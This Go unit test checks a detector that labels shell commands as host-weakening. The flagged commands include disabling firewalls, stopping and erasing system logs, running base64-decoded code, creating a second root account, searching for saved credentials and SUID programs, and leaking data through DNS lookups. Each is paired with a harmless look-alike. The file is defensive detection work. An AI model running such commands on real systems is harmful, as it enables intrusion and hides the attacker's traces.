package runtime

import "testing"

func TestCommandsThatWeakenAComputer(t *testing.T) {
	for line, want := range map[string]string{
		"iptables -F":                           "Firewall Switched Off",
		"iptables -w -P INPUT ACCEPT":           "Firewall Switched Off",
		"nft flush ruleset":                     "Firewall Switched Off",
		"ufw --force disable":                   "Firewall Switched Off",
		"systemctl disable --now firewalld":     "Firewall Switched Off",
		"iptables -F DOCKER":                    "",
		"iptables -t nat -F DOCKER":             "",
		"iptables -A INPUT -s 10.0.0.1 -j DROP": "",
		"iptables -P INPUT DROP":                "",
		"systemctl restart nftables":            "",
		"ufw status":                            "",

		"systemctl stop rsyslog": "System Log Switched Off",
		"service auditd stop":    "System Log Switched Off",
		"pkill -9 auditd":        "System Log Switched Off",
		"auditctl -D":            "System Log Switched Off",
		"sed -i s/Storage=auto/Storage=none/ /etc/systemd/journald.conf": "System Log Switched Off",
		"systemctl kill -s HUP rsyslog.service":                          "",
		"pkill -HUP rsyslogd":                                            "",
		"systemctl restart rsyslog":                                      "",
		"auditctl -R /etc/audit/audit.rules":                             "",

		"rm -rf /var/log/messages":                   "System Log Erased",
		"unlink /var/log/auth.log":                   "System Log Erased",
		"truncate -s 0 /var/log/syslog":              "System Log Erased",
		"dd of=/var/log/syslog if=/dev/zero count=5": "System Log Erased",
		"sh -c cat /dev/null > /var/log/wtmp":        "System Log Erased",
		"rm -rf /var/log/*":                          "System Log Erased",
		"rm -f /var/log/syslog.7.gz":                 "",
		"rm -rf /var/log/nginx/old":                  "",
		"tail -50 /var/log/syslog":                   "",
		"sh -c echo done >> /var/log/syslog":         "",
		"cp /var/log/syslog /srv/case-12/":           "",

		"bash -c echo aWQ= | base64 -d | bash":                                "Hidden Program Text Was Run",
		"sh -c printf aWQ= | base64 --decode | sudo sh":                       "Hidden Program Text Was Run",
		"python3 -c import base64;exec(base64.b64decode('aWQ='))":             "Hidden Program Text Was Run",
		"python3 -c import base64,os;c=base64.b64decode('aWQ=');os.system(c)": "Hidden Program Text Was Run",
		"php -r eval(base64_decode('aWQ='));":                                 "Hidden Program Text Was Run",
		"sh -c base64 -d key.b64 > key.pem":                                   "",
		"sh -c echo e30= | base64 -d | jq .":                                  "",
		"python3 -c import base64;print(base64.b64decode('aWQ='))":            "",
		"sh -c kubectl get secret db -o jsonpath={.data.p} | base64 -d":       "",

		"crontab /tmp/jobs":              "Planned Tasks Loaded From An Open Folder",
		"crontab -u www-data /dev/shm/x": "Planned Tasks Loaded From An Open Folder",
		"crontab -l":                     "",
		"crontab -":                      "",
		"crontab /home/deploy/cron.txt":  "",

		"useradd -o -u 0 -g 0 helper":       "Second Root Account",
		"usermod -ou 0 helper":              "Second Root Account",
		"useradd -m -u 1001 deploy":         "",
		"useradd -m -g 0 deploy":            "",
		"usermod nobody -s /bin/sh":         "System Account Can Now Sign In",
		"chsh -s /bin/bash www-data":        "System Account Can Now Sign In",
		"usermod -s /usr/sbin/nologin mail": "",
		"chsh -s /usr/bin/zsh alice":        "",
		"usermod -aG sudo deploy":           "",

		"find / -name .netrc -type f":                       "Disk Searched For Saved Passwords",
		"find /root -path */.kube/config -type f":           "Disk Searched For Saved Passwords",
		"find . -name .env":                                 "",
		"find /home/deploy/app -name .env":                  "",
		"find / -xdev -size +100M":                          "",
		"find /var/log -name *.log -mtime -1":               "",
		"rsync -Rr /root/.gnupg /tmp/out":                   "Keys Copied To An Open Folder",
		"cp -r /home/a/.ssh /srv/backup/":                   "",
		"find /usr/bin -perm -4000":                         "Search For Programs That Run As Root",
		"find / -perm -u=s -type f":                         "Search For Programs That Run As Root",
		"getcap -r /":                                       "Search For Programs That Run As Root",
		"find /srv/www -perm 644":                           "",
		"find /var/www -perm -o+w":                          "",
		"insmod /tmp/x.ko":                                  "Kernel Module From An Open Folder",
		"insmod /lib/modules/6.8.0/kernel/net/tun.ko":       "",
		"chattr -i /etc/passwd":                             "Lock On A Password File Removed",
		"chattr +i /etc/passwd":                             "",
		"dig @8.8.8.8 dGhpcyBpcyBhIHNlY3JldA==.example.com": "Data Hidden In A Name Lookup",
		"dig +short example.com":                            "",
		"dig TXT s1._domainkey.example.com":                 "",
	} {
		got := ""
		for _, c := range attackCommands {
			if c.in(line, "") {
				got += c.title
			}
		}
		if got != want {
			t.Errorf("%s: got %q, want %q", line, got, want)
		}
	}
}
